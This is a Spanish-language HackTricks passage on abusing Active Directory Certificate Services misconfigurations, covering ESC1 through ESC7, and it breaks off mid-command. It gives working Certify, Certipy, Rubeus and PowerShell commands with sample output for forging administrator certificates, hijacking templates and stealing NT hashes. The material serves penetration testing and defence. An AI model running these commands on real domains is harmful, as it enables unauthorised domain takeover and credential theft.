# <span class="translation-source-anchor" id="ad-cs-domain-escalation"></span>Escalada de dominio de AD CS

{{#include ../../../banners/hacktricks-training.md}}


**Este es un resumen de las secciones sobre técnicas de escalada de las publicaciones:**

- [https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)<sup>[[6]](#references)</sup>
- [https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7](https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7)<sup>[[7]](#references)</sup>
- [https://github.com/ly4k/Certipy](https://github.com/ly4k/Certipy)

## <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc1"></span>Plantillas de certificado mal configuradas - ESC1

### <span class="translation-source-anchor" id="explanation"></span>Explicación

### <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc1-explained"></span>Explicación de las plantillas de certificado mal configuradas - ESC1

- **La CA empresarial concede derechos de inscripción a usuarios con pocos privilegios.**
- **No se requiere la aprobación de un responsable.**
- **No se necesitan firmas de personal autorizado.**
- **Los descriptores de seguridad de las plantillas de certificado son demasiado permisivos, lo que permite que usuarios con pocos privilegios obtengan derechos de inscripción.**
- **Las plantillas de certificado están configuradas para definir EKU que facilitan la autenticación:**
  - Se incluyen identificadores de uso extendido de clave (EKU), como Autenticación de cliente (OID 1.3.6.1.5.5.7.3.2), Autenticación de cliente PKINIT (1.3.6.1.5.2.3.4), Inicio de sesión con tarjeta inteligente (OID 1.3.6.1.4.1.311.20.2.2), Cualquier propósito (OID 2.5.29.37.0) o ningún EKU (SubCA).
- **La plantilla permite que los solicitantes incluyan un subjectAltName en la solicitud de firma de certificado (CSR):**
  - Si está presente, Active Directory (AD) da prioridad al subjectAltName (SAN) de un certificado para verificar la identidad. Esto significa que, al especificar el SAN en una CSR, se puede solicitar un certificado para suplantar a cualquier usuario (por ejemplo, un administrador de dominio). La posibilidad de que el solicitante especifique un SAN se indica en el objeto de AD de la plantilla de certificado mediante la propiedad `mspki-certificate-name-flag`. Esta propiedad es una máscara de bits, y la presencia del indicador `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` permite que el solicitante especifique el SAN.

> [!CAUTION]
> Estas opciones identifican una posible plantilla ESC1, no una vía de suplantación ya completada. Comprueba que la entidad de seguridad objetivo pueda inscribirse en una CA que publique la plantilla, que se permita la inscripción en la CA y que el certificado emitido cumpla las reglas de asignación segura de SID del punto de autenticación. Los KDC actuales con parches pueden rechazar un UPN solicitado cuando el SID del certificado no coincide con el del objetivo; consulta [la guía de Microsoft sobre la asignación de certificados](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

Los derechos de inscripción concedidos a **Domain Computers** pueden hacer que una identidad de equipo preparada sea apta, incluso cuando el usuario original no pueda inscribirse. Evalúa por separado los derechos de la entidad de seguridad del equipo. Comprueba `msPKI-Minimal-Key-Size` antes de realizar una solicitud: una plantilla que requiera claves RSA de 4096 bits rechazará el valor predeterminado de 2048 bits del cliente. Un SID objetivo proporcionado en la solicitud puede resolver una discrepancia de SID solo si la CA y el KDC aceptan el certificado resultante y su asignación; ni los indicadores de la plantilla ni una ACE de inscripción lo demuestran por sí solos.

Esta función se habilita a veces para permitir que productos o servicios de implementación generen sobre la marcha certificados HTTPS o de host, o por falta de comprensión.

Cabe señalar que crear un certificado con esta opción genera una advertencia, lo que no ocurre cuando se duplica una plantilla de certificado existente (como la plantilla `WebServer`, que tiene habilitado `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT`) y luego se modifica para incluir un OID de autenticación.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="abuse"></span>Uso indebido

Para **buscar plantillas de certificado vulnerables** , puedes ejecutar:

```bash
Certify.exe find /vulnerable
certipy find -username john@corp.local -password Passw0rd -dc-ip 172.16.126.128
```

Para **aprovechar esta vulnerabilidad e hacerse pasar por un administrador** , se podría ejecutar:

```bash
# Impersonate by setting SAN to a target principal (UPN or sAMAccountName)
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator@corp.local

# Optionally pin the target's SID into the request (post-2022 SID mapping aware)
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator /sid:S-1-5-21-1111111111-2222222222-3333333333-500

# Some CAs accept an otherName/URL SAN attribute carrying the SID value as well
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator \
  /url:tag:microsoft.com,2022-09-14:sid:S-1-5-21-1111111111-2222222222-3333333333-500

# Certipy equivalent
certipy req -username john@corp.local -password Passw0rd! -target-ip ca.corp.local -ca 'corp-CA' \
  -template 'ESC1' -upn 'administrator@corp.local'
```

Luego puedes convertir el **certificado generado al formato `.pfx`** y volver a usarlo para **autenticarte con Rubeus o certipy** :<sup>[[5]](#references)</sup>

```bash
Rubeus.exe asktgt /user:localdomain /certificate:localadmin.pfx /password:password123! /ptt
certipy auth -pfx 'administrator.pfx' -username 'administrator' -domain 'corp.local' -dc-ip 172.16.19.100
```

Los binarios de Windows «Certreq.exe» y «Certutil.exe» se pueden usar para generar el PFX: https://gist.github.com/b4cktr4ck2/95a9b908e57460d9958e8238f85ef8ee

La enumeración de plantillas de certificado en el esquema de configuración del bosque de AD, en concreto aquellas que no requieren aprobación ni firmas y que tienen un EKU de autenticación de cliente o de inicio de sesión con tarjeta inteligente, y cuya marca `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` está habilitada, se puede realizar ejecutando la siguiente consulta LDAP:

```
(&(objectclass=pkicertificatetemplate)(!(mspki-enrollmentflag:1.2.840.113556.1.4.804:=2))(|(mspki-ra-signature=0)(!(mspki-rasignature=*)))(|(pkiextendedkeyusage=1.3.6.1.4.1.311.20.2.2)(pkiextendedkeyusage=1.3.6.1.5.5.7.3.2)(pkiextendedkeyusage=1.3.6.1.5.2.3.4)(pkiextendedkeyusage=2.5.29.37.0)(!(pkiextendedkeyusage=*)))(mspkicertificate-name-flag:1.2.840.113556.1.4.804:=1))
```

## <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc2"></span>Plantillas de certificado mal configuradas - ESC2

### <span class="translation-source-anchor" id="explanation-1"></span>Explicación

El segundo escenario de abuso es una variación del primero:

1. La CA empresarial concede derechos de inscripción a usuarios con pocos privilegios.
2. El requisito de aprobación del administrador está deshabilitado.
3. Se omite el requisito de firmas autorizadas.
4. Un descriptor de seguridad demasiado permisivo en la plantilla de certificado concede derechos de inscripción de certificados a usuarios con pocos privilegios.
5. **La plantilla de certificado está definida para incluir el EKU Any Purpose o ningún EKU.**

El **EKU Any Purpose** permite que un atacante obtenga un certificado para **cualquier propósito**, incluida la autenticación de cliente, la autenticación de servidor, la firma de código, etc. Para explotar este escenario se puede emplear la misma **técnica utilizada para ESC3** .

Los certificados **sin EKU**, que actúan como certificados de CA subordinada, se pueden explotar para **cualquier propósito** y **también se pueden usar para firmar certificados nuevos**. Por lo tanto, un atacante podría especificar EKU o campos arbitrarios en los certificados nuevos utilizando un certificado de CA subordinada.

Sin embargo, los certificados nuevos creados para la **autenticación de dominio** no funcionarán si el objeto **`NTAuthCertificates`** no confía en la CA subordinada, que es la configuración predeterminada. Aun así, un atacante puede crear **certificados nuevos con cualquier EKU** y valores de certificado arbitrarios. Estos podrían **utilizarse indebidamente** para una amplia variedad de propósitos (p. ej., firma de código, autenticación de servidor, etc.) y podrían tener implicaciones importantes para otras aplicaciones de la red, como SAML, AD FS o IPSec.<sup>[[6]](#references)</sup>

Para enumerar las plantillas que coinciden con este escenario en el esquema de configuración del bosque de AD, se puede ejecutar la siguiente consulta LDAP:

```
(&(objectclass=pkicertificatetemplate)(!(mspki-enrollmentflag:1.2.840.113556.1.4.804:=2))(|(mspki-ra-signature=0)(!(mspki-rasignature=*)))(|(pkiextendedkeyusage=2.5.29.37.0)(!(pkiextendedkeyusage=*))))
```

## <span class="translation-source-anchor" id="misconfigured-enrolment-agent-templates---esc3"></span>Plantillas de agente de inscripción mal configuradas - ESC3

### <span class="translation-source-anchor" id="explanation-2"></span>Explicación

Este escenario es como el primero y el segundo, pero **abusa de** un **EKU diferente** (Agente de solicitud de certificados) y **2 plantillas diferentes** (por lo tanto, tiene 2 conjuntos de requisitos),

El **EKU de agente de solicitud de certificados** (OID 1.3.6.1.4.1.311.20.2.1), conocido como **agente de inscripción** en la documentación de Microsoft, permite que una entidad principal **solicite** un **certificado** **en nombre de otro usuario**.

El **«agente de inscripción»** se inscribe en una **plantilla** de este tipo y usa el **certificado resultante para firmar conjuntamente una CSR en nombre del otro usuario**. Luego **envía** la **CSR con firma conjunta** a la CA y se inscribe en una **plantilla** que **permite «inscribirse en nombre de»**, y la CA responde con un **certificado que pertenece al «otro» usuario**.<sup>[[6]](#references)</sup>

**Requisitos 1:**

- La CA empresarial concede derechos de inscripción a usuarios con pocos privilegios.
- Se omite el requisito de aprobación del administrador.
- No se exige ninguna firma autorizada.
- El descriptor de seguridad de la plantilla de certificado es excesivamente permisivo y concede derechos de inscripción a usuarios con pocos privilegios.
- La plantilla de certificado incluye el EKU de agente de solicitud de certificados, lo que permite solicitar otras plantillas de certificados en nombre de otras entidades principales.

**Requisitos 2:**

- La CA empresarial concede derechos de inscripción a usuarios con pocos privilegios.
- Se omite la aprobación del administrador.
- Una plantilla de destino de la versión 1 puede aceptar un agente de inscripción sin controles granulares más recientes para la política de emisión; para la versión 2 o posteriores, evalúe los requisitos de emisión de la política de aplicación y las firmas autorizadas, en lugar de excluir la plantilla únicamente por su versión.
- Un EKU definido en la plantilla de certificado permite la autenticación de dominio.
- La CA no aplica restricciones para los agentes de inscripción.

La CA elegida también debe publicar la plantilla de destino, permitir que la cuenta de destino se inscriba y admitir el uso previsto para la autenticación de dominio. Compruebe los atributos obligatorios de asunto/SAN de esa cuenta; por ejemplo, una plantilla que construye el asunto a partir del correo electrónico de AD no puede emitir un certificado para una cuenta que no tenga el valor `mail` obligatorio. Un certificado de agente por sí solo no cumple estos requisitos de la plantilla de destino.

### <span class="translation-source-anchor" id="abuse-1"></span>Uso indebido

Puede usar [**Certify**](https://github.com/GhostPack/Certify) o [**Certipy**](https://github.com/ly4k/Certipy) para abusar de este escenario:<sup>[[4]](#references)</sup>

```bash
# Request an enrollment agent certificate
Certify.exe request /ca:DC01.DOMAIN.LOCAL\DOMAIN-CA /template:Vuln-EnrollmentAgent
certipy req -username john@corp.local -password Passw0rd! -target-ip ca.corp.local' -ca 'corp-CA' -template 'templateName'

# Enrollment agent certificate to issue a certificate request on behalf of
# another user to a template that allow for domain authentication
Certify.exe request /ca:DC01.DOMAIN.LOCAL\DOMAIN-CA /template:User /onbehalfof:CORP\itadmin /enrollment:enrollmentcert.pfx /enrollcertpwd:asdf
certipy req -username john@corp.local -password Pass0rd! -target-ip ca.corp.local -ca 'corp-CA' -template 'User' -on-behalf-of 'corp\administrator' -pfx 'john.pfx'

# Use Rubeus with the certificate to authenticate as the other user
Rubeu.exe asktgt /user:CORP\itadmin /certificate:itadminenrollment.pfx /password:asdf
```

Las CA empresariales pueden restringir los **usuarios** a quienes se permite **obtener** un **certificado de agente de inscripción**, las plantillas en las que se permite que los **agentes** se inscriban y las **cuentas** en nombre de las cuales puede actuar el agente de inscripción. Esto se consigue abriendo el **complemento** `certsrc.msc`, **haciendo clic con el botón derecho en la CA**, **haciendo clic en Propiedades** y luego **navegando** hasta la pestaña «Agentes de inscripción».

Sin embargo, se señala que la configuración **predeterminada** de las CA es «**No restringir los agentes de inscripción**». Cuando los administradores habilitan la restricción de los agentes de inscripción configurándola como «Restringir los agentes de inscripción», la configuración predeterminada sigue siendo extremadamente permisiva. Permite que **Todos** tengan acceso para inscribirse en todas las plantillas como cualquier usuario.

### <span class="translation-source-anchor" id="windows-only-powershell-pocs-with-certi-bhai"></span>Pruebas de concepto de PowerShell exclusivas para Windows con Certi-Bhai

[**Certi-Bhai**](https://github.com/incredibleindishell/Certi-Bhai) permite probar ESC1 y ESC2/ESC3 sin Certify ni Certipy. Sus scripts crean una clave RSA exportable de 2048 bits con la API COM `X509Enrollment`, generan una solicitud PKCS#10, detectan el primer `pKIEnrollmentService` a través de LDAP y la envían mediante `CertificateAuthority.Request`, instalan la respuesta en `Cert:\CurrentUser\My` y exportan un PFX codificado en Base64. El script ESC1 agrega un SAN UPN elegido por el atacante (`XCN_CERT_ALT_NAME_USER_PRINCIPLE_NAME`, valor `0xb`), mientras que los scripts ESC2/ESC3 usan el primer certificado para firmar una solicitud PKCS#7 en nombre de otro.<sup>[[27]](#references)</sup>

```powershell
# ESC1: supply the identity in the subject and UPN SAN
.\ESC1\esc1.ps1 -subjectName "CN=Administrator,CN=Users,DC=corp,DC=local" `
  -altName "administrator@corp.local" -templateName "VulnESC1" -pfxPass "PfxPass!"

# ESC2/ESC3: obtain an agent-capable certificate, then enroll for the target
.\ESC3\esc3_working.ps1 -templateName "VulnEnrollmentAgent" `
  -target_user "administrator" -domain "CORP" -pfxPass "PfxPass!"
```

Los scripts muestran la representación Base64 del **PFX**, que incluye la clave privada, para usarla directamente con Rubeus. No la sustituyas por `[Convert]::ToBase64String($cert.RawData)`: `RawData` codifica únicamente el certificado público y no puede firmar la solicitud PKINIT.<sup>[[5]](#references)[[27]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:administrator /certificate:<BASE64_PFX> /password:PfxPass! /nowrap
```

## <span class="translation-source-anchor" id="vulnerable-certificate-template-access-control---esc4"></span>Control de acceso vulnerable a plantillas de certificados - ESC4

### <span class="translation-source-anchor" id="explanation-3"></span>**Explicación**

El **descriptor de seguridad** de las **plantillas de certificados** define los **permisos** que poseen determinados **principales de AD** en relación con la plantilla.

Si un **atacante** posee los **permisos** necesarios para **modificar** una **plantilla** e **implementar** cualquiera de las **configuraciones incorrectas explotables** descritas en las **secciones anteriores**, podría facilitarse la escalada de privilegios.

Entre los permisos importantes aplicables a las plantillas de certificados se incluyen:<sup>[[6]](#references)</sup>

- **Propietario:** otorga control implícito sobre el objeto y permite modificar cualquiera de sus atributos.
- **FullControl:** otorga autoridad completa sobre el objeto, incluida la capacidad de modificar cualquiera de sus atributos.
- **WriteOwner:** permite cambiar el propietario del objeto por un principal bajo el control del atacante.
- **WriteDacl:** permite modificar los controles de acceso, lo que podría otorgar FullControl al atacante.
- **WriteProperty:** autoriza la edición de cualquier propiedad del objeto.

Revisa también la DACL del contenedor `CN=Certificate Templates,CN=Public Key Services,CN=Services,...`. Una ACE `CreateChild` aplicable, cuyo ámbito se limite a la clase [`pKICertificateTemplate`](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adsc/db4b45f7-e57a-4ae1-9b8f-1b107b69d98c), o un control total amplio, es una opción para crear un nuevo objeto de plantilla. [La documentación de Microsoft](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-wcce/9279abb2-3dfa-4631-845c-43c187ac4b44) indica que el contenedor alberga estos objetos de plantilla. Revisa las ACE de denegación coincidentes y la herencia antes de decidir si la creación puede llevarse a cabo. Una plantilla creada no emite un certificado por sí sola: una CA debe publicarla, la entidad solicitante necesita acceso de inscripción y el certificado debe asignarse a la identidad prevista en el endpoint de autenticación.

### <span class="translation-source-anchor" id="abuse-2"></span>Uso indebido

Para identificar entidades con permisos de edición sobre plantillas y otros objetos PKI, enumera con Certify:

```bash
Certify.exe find /showAllPermissions
Certify.exe pkiobjects /domain:corp.local /showAdmins
```

Un ejemplo de escalada de privilegios como la anterior:

<figure><img src="../../../images/image (814).png" alt=""><figcaption></figcaption></figure>

ESC4 se produce cuando un usuario tiene privilegios de escritura sobre una plantilla de certificado. Por ejemplo, se puede aprovechar para sobrescribir la configuración de la plantilla y hacerla vulnerable a ESC1.

Una plantilla que ya permite que quien solicita el certificado proporcione el asunto, pero que solo tiene el uso de autenticación de servidor, no es por sí sola una plantilla para el inicio de sesión de usuarios. Con derechos efectivos de control de la plantilla, un atacante podría cambiar sus EKU de autenticación o las directivas de aplicación antes de solicitar un certificado; [Microsoft documenta la finalidad de inicio de sesión de la EKU de inicio de sesión con tarjeta inteligente](https://learn.microsoft.com/en-us/windows-server/identity/ad-cs/certificate-template-concepts). Verifica que una CA publique la plantilla modificada, que el solicitante pueda inscribirse, que se cumplan los requisitos de aprobación/firma y que el certificado emitido se asigne a la cuenta prevista. En particular, los [controladores de dominio con los parches aplicados y en modo de cumplimiento total](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers) rechazan los certificados sin una asignación sólida; añadir el UPN de destino a una solicitud no elude ese requisito.

Como podemos ver en la ruta anterior, solo `JOHNPC` tiene estos privilegios, pero nuestro usuario `JOHN` tiene la nueva relación `AddKeyCredentialLink` con `JOHNPC`. Como esta técnica está relacionada con los certificados, también he implementado este ataque, conocido como [credenciales Shadow](https://posts.specterops.io/shadow-credentials-abusing-key-trust-account-mapping-for-takeover-8ee1a53566ab).<sup>[[8]](#references)</sup> Aquí tienes un pequeño adelanto del comando `shadow auto` de Certipy para recuperar el hash NT de la víctima.

```bash
certipy shadow auto 'corp.local/john:Passw0rd!@dc.corp.local' -account 'johnpc'
```

**Certipy** puede sobrescribir la configuración de una plantilla de certificado con un solo comando. De **forma predeterminada**, Certipy **sobrescribirá** la configuración para hacerla **vulnerable a ESC1**. También podemos especificar el parámetro **`-save-old` para guardar la configuración anterior**, lo que será útil para **restaurar** la configuración después del ataque.

```bash
# Make template vuln to ESC1
certipy template -username john@corp.local -password Passw0rd -template ESC4-Test -save-old

# Exploit ESC1
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template ESC4-Test -upn administrator@corp.local

# Restore config
certipy template -username john@corp.local -password Passw0rd -template ESC4-Test -configuration ESC4-Test.json
```

## <span class="translation-source-anchor" id="vulnerable-pki-object-access-control---esc5"></span>Control de acceso vulnerable a objetos PKI - ESC5

### <span class="translation-source-anchor" id="explanation-4"></span>Explicación

La extensa red de relaciones interconectadas basadas en ACL, que incluye varios objetos además de las plantillas de certificados y la autoridad de certificación, puede afectar a la seguridad de todo el sistema AD CS. Entre estos objetos, que pueden repercutir considerablemente en la seguridad, se incluyen:

- El objeto de equipo de AD del servidor de la CA, que puede verse comprometido mediante mecanismos como S4U2Self o S4U2Proxy.
- El servidor RPC/DCOM del servidor de la CA.
- Cualquier objeto o contenedor descendiente de AD dentro de la ruta de contenedores específica `CN=Public Key Services,CN=Services,CN=Configuration,DC=<DOMAIN>,DC=<COM>`. Esta ruta incluye, entre otros, contenedores y objetos como el contenedor Certificate Templates, el contenedor Certification Authorities, el objeto NTAuthCertificates y el contenedor Enrollment Services.

La seguridad del sistema PKI puede verse comprometida si un atacante con pocos privilegios logra controlar cualquiera de estos componentes críticos.<sup>[[6]](#references)</sup>

## EDITF_ATTRIBUTESUBJECTALTNAME2 - ESC6

### <span class="translation-source-anchor" id="explanation-5"></span>Explicación

El tema tratado en la [**publicación de CQure Academy**](https://cqureacademy.com/blog/enhanced-key-usage) también aborda las implicaciones del indicador **`EDITF_ATTRIBUTESUBJECTALTNAME2`** , tal como las describe Microsoft. Cuando se activa en una entidad de certificación (CA), esta configuración permite incluir **valores definidos por el usuario** en el **nombre alternativo del sujeto** de **cualquier solicitud**, incluidas las creadas a partir de Active Directory®. Por consiguiente, esta disposición permite que un **intruso** se inscriba mediante **cualquier plantilla** configurada para la **autenticación** del dominio, en concreto, aquellas que permiten la inscripción de usuarios **sin privilegios** , como la plantilla Usuario estándar. Como resultado, se puede obtener un certificado que permita al intruso autenticarse como administrador del dominio o como **cualquier otra entidad activa** dentro del dominio.<sup>[[9]](#references)</sup>

**Nota**: El método para añadir **nombres alternativos** a una solicitud de firma de certificado (CSR) mediante el argumento `-attrib "SAN:"` en `certreq.exe` (denominado «pares de valores de nombre») **difiere** de la estrategia de explotación de SAN en ESC1. Aquí, la diferencia radica en **cómo se encapsula la información de la cuenta**: en un atributo del certificado, en lugar de una extensión.

### <span class="translation-source-anchor" id="abuse-3"></span>Uso indebido

Para comprobar si la configuración está activada, las organizaciones pueden usar el siguiente comando con `certutil.exe`:

```bash
certutil -config "CA_HOST\CA_NAME" -getreg "policy\EditFlags"
```

Esta operación utiliza esencialmente el **acceso remoto al registro**, por lo que una alternativa sería:

```bash
reg.exe query \\<CA_SERVER>\HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration\<CA_NAME>\PolicyModules\CertificateAuthority_MicrosoftDefault.Policy\ /v EditFlags
```

Herramientas como [**Certify**](https://github.com/GhostPack/Certify) y [**Certipy**](https://github.com/ly4k/Certipy) pueden detectar esta configuración incorrecta y explotarla:<sup>[[4]](#references)</sup>

```bash
# Detect vulnerabilities, including this one
Certify.exe find

# Exploit vulnerability
Certify.exe request /ca:dc.domain.local\theshire-DC-CA /template:User /altname:localadmin
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template User -upn administrator@corp.local
```

Para modificar estos ajustes, suponiendo que se tengan privilegios de **administrador del dominio** o equivalentes, se puede ejecutar el siguiente comando desde cualquier estación de trabajo:

```bash
certutil -config "CA_HOST\CA_NAME" -setreg policy\EditFlags +EDITF_ATTRIBUTESUBJECTALTNAME2
```

Para desactivar esta configuración en el entorno, se puede quitar el indicador con:

```bash
certutil -config "CA_HOST\CA_NAME" -setreg policy\EditFlags -EDITF_ATTRIBUTESUBJECTALTNAME2
```

> [!WARNING]
> Tras las actualizaciones de seguridad de mayo de 2022, los **certificados** recién emitidos incluirán una **extensión de seguridad** que incorpora la propiedad **`objectSid` del solicitante**. En ESC1, este SID se deriva del SAN especificado. Sin embargo, en **ESC6**, el SID refleja el **`objectSid` del solicitante**, no el SAN.\
> Para explotar ESC6, es esencial que el sistema sea vulnerable a ESC10 (asignaciones de certificados débiles), que da prioridad al **SAN sobre la nueva extensión de seguridad**.

## <span class="translation-source-anchor" id="vulnerable-certificate-authority-access-control---esc7"></span>Control de acceso vulnerable a la entidad de certificación - ESC7

### <span class="translation-source-anchor" id="attack-1"></span>Ataque 1

#### <span class="translation-source-anchor" id="explanation-6"></span>Explicación

El control de acceso a una entidad de certificación se gestiona mediante un conjunto de permisos que regulan las acciones de la CA. Estos permisos se pueden consultar accediendo a `certsrv.msc`, haciendo clic con el botón derecho en una CA, seleccionando las propiedades y, a continuación, yendo a la pestaña Seguridad. Además, se pueden enumerar los permisos mediante el módulo PSPKI con comandos como:

```bash
Get-CertificationAuthority -ComputerName dc.domain.local | Get-CertificationAuthorityAcl | select -expand Access
```

Esto proporciona información sobre los derechos principales, a saber, **`ManageCA`** y **`ManageCertificates`**, que corresponden respectivamente a los roles de «administrador de CA» y «administrador de certificados».<sup>[[6]](#references)</sup>

#### <span class="translation-source-anchor" id="abuse-4"></span>Uso indebido

Tener derechos de **`ManageCA`** en una autoridad de certificación permite al principal manipular la configuración de forma remota mediante PSPKI. Esto incluye activar la marca **`EDITF_ATTRIBUTESUBJECTALTNAME2`** para permitir la especificación de SAN en cualquier plantilla, un aspecto fundamental de la escalada de dominio.

Este proceso se puede simplificar mediante el cmdlet **Enable-PolicyModuleFlag** de PSPKI, que permite realizar modificaciones sin interactuar directamente con la interfaz gráfica.

Tener derechos de **`ManageCertificates`** permite aprobar solicitudes pendientes y, de este modo, eludir la protección de «aprobación del administrador de certificados de la CA».

Se puede utilizar una combinación de los módulos **Certify** y **PSPKI** para solicitar, aprobar y descargar un certificado:

```bash
# Request a certificate that will require an approval
Certify.exe request /ca:dc.domain.local\theshire-DC-CA /template:ApprovalNeeded
[...]
[*] CA Response      : The certificate is still pending.
[*] Request ID       : 336
[...]

# Use PSPKI module to approve the request
Import-Module PSPKI
Get-CertificationAuthority -ComputerName dc.domain.local | Get-PendingRequest -RequestID 336 | Approve-CertificateRequest

# Download the certificate
Certify.exe download /ca:dc.domain.local\theshire-DC-CA /id:336
```

### <span class="translation-source-anchor" id="attack-2"></span>Ataque 2

#### <span class="translation-source-anchor" id="explanation-7"></span>Explicación

> [!WARNING]
> En el **ataque anterior** , se usaron los permisos **`Manage CA`** para **activar** la marca **EDITF_ATTRIBUTESUBJECTALTNAME2** y ejecutar el **ataque ESC6**, pero esto no tendrá ningún efecto hasta que se reinicie el servicio de CA (`CertSvc`). Cuando un usuario tiene el derecho de acceso `Manage CA`, también se le permite **reiniciar el servicio**. Sin embargo, **eso no significa que el usuario pueda reiniciar el servicio de forma remota**. Además, es posible que E**SC6 no funcione de forma inmediata** en la mayoría de los entornos con parches debido a las actualizaciones de seguridad de mayo de 2022.

Por lo tanto, aquí se presenta otro ataque.

Perquisites:

- Solo el permiso **`ManageCA`**
- Permiso **`Manage Certificates`** (se puede conceder desde **`ManageCA`**)
- La plantilla de certificado **`SubCA`** debe estar **habilitada** (se puede habilitar desde **`ManageCA`**)

La técnica se basa en que los usuarios con el derecho de acceso `Manage CA` _y_ `Manage Certificates` pueden **emitir solicitudes de certificado rechazadas**. La plantilla de certificado **`SubCA`** es **vulnerable a ESC1**, pero **solo los administradores** pueden inscribirse en la plantilla. Por lo tanto, un **usuario** puede **solicitar** inscribirse en **`SubCA`** —lo que será **rechazado**—, pero **luego el administrador la emitirá**.<sup>[[6]](#references)</sup>

#### <span class="translation-source-anchor" id="abuse-5"></span>Uso indebido

Puedes **concederte el derecho de acceso `Manage Certificates`** agregando tu usuario como nuevo responsable.

```bash
certipy ca -ca 'corp-DC-CA' -add-officer john -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully added officer 'John' on 'corp-DC-CA'
```

La plantilla **`SubCA`** se puede **habilitar en la CA** con el parámetro `-enable-template`. De forma predeterminada, la plantilla `SubCA` está habilitada.

```bash
# List templates
certipy ca -username john@corp.local -password Passw0rd! -target-ip ca.corp.local -ca 'corp-CA' -enable-template 'SubCA'
## If SubCA is not there, you need to enable it

# Enable SubCA
certipy ca -ca 'corp-DC-CA' -enable-template SubCA -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully enabled 'SubCA' on 'corp-DC-CA'
```

Si hemos cumplido los requisitos previos para este ataque, podemos empezar **solicitando un certificado basado en la plantilla `SubCA`**.

**Esta solicitud será denegada**, pero guardaremos la clave privada y anotaremos el ID de la solicitud.

```bash
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template SubCA -upn administrator@corp.local
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[-] Got error while trying to request certificate: code: 0x80094012 - CERTSRV_E_TEMPLATE_DENIED - The permissions on the certificate template do not allow the current user to enroll for this type of certificate.
[*] Request ID is 785
Would you like to save the private key? (y/N) y
[*] Saved private key to 785.key
[-] Failed to request certificate
```

Con nuestros permisos de **`Manage CA` y `Manage Certificates`**, luego podemos **emitir la solicitud de certificado fallida** con el comando `ca` y el parámetro `-issue-request <request ID>`.

```bash
certipy ca -ca 'corp-DC-CA' -issue-request 785 -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully issued certificate
```

Y, por último, podemos **recuperar el certificado emitido** con el comando `req` y el parámetro `-retrieve <request ID>`.

```bash
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -retrieve 785
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Rerieving certificate with ID 785
[*] Successfully retrieved certificate
[*] Got certificate with UPN 'administrator@corp.local'
[*] Certificate has no object SID
[*] Loaded private key from '785.key'
[*] Saved certificate and private key to 'administrator.pfx'
```

### <span class="translation-source-anchor" id="attack-3--manage-certificates-extension-abuse-setextension"></span>Ataque 3: abuso de la extensión Manage Certificates (SetExtension)

#### <span class="translation-source-anchor" id="explanation-8"></span>Explicación

Además de los abusos clásicos de ESC7 (habilitar atributos EDITF o aprobar solicitudes pendientes), **Certify 2.0** reveló una nueva primitiva que solo requiere el rol *Manage Certificates* (también conocido como **Certificate Manager / Officer**) en la CA empresarial.<sup>[[3]](#references)</sup>

Cualquier entidad principal que tenga *Manage Certificates* puede ejecutar el método RPC `ICertAdmin::SetExtension`.  Aunque tradicionalmente las CA legítimas usaban el método para actualizar extensiones en solicitudes **pendientes** , un atacante puede abusar de él para **añadir una extensión de certificado no predeterminada** (por ejemplo, un OID personalizado de directiva de emisión de certificados, como `1.1.1.1`) a una solicitud en espera de aprobación.

Como la plantilla objetivo **no define un valor predeterminado para esa extensión**, la CA NO sobrescribirá el valor controlado por el atacante cuando finalmente se emita la solicitud. Por lo tanto, el certificado resultante contiene una extensión elegida por el atacante que puede:

* Cumplir los requisitos de directivas de aplicación o de emisión de otras plantillas vulnerables (lo que conduce a una escalada de privilegios).
* Inyectar EKU o directivas adicionales que otorguen al certificado una confianza inesperada en sistemas de terceros.

En resumen, *Manage Certificates* —considerado anteriormente la parte «menos poderosa» de ESC7— ahora puede aprovecharse para lograr una escalada completa de privilegios o persistencia a largo plazo, sin modificar la configuración de la CA ni requerir el permiso más restrictivo *Manage CA* .

#### <span class="translation-source-anchor" id="abusing-the-primitive-with-certify-20"></span>Abuso de esta primitiva con Certify 2.0

1. **Envía una solicitud de certificado que quede *pendiente*.** Esto se puede forzar con una plantilla que requiera la aprobación de un administrador:
   ```powershell
   Certify.exe request --ca SERVER\\CA-NAME --template SecureUser --subject "CN=User" --manager-approval
   # Take note of the returned Request ID
   ```

2. **Añade una extensión personalizada a la solicitud pendiente** con el nuevo comando `manage-ca`:
   ```powershell
   Certify.exe manage-ca --ca SERVER\\CA-NAME \
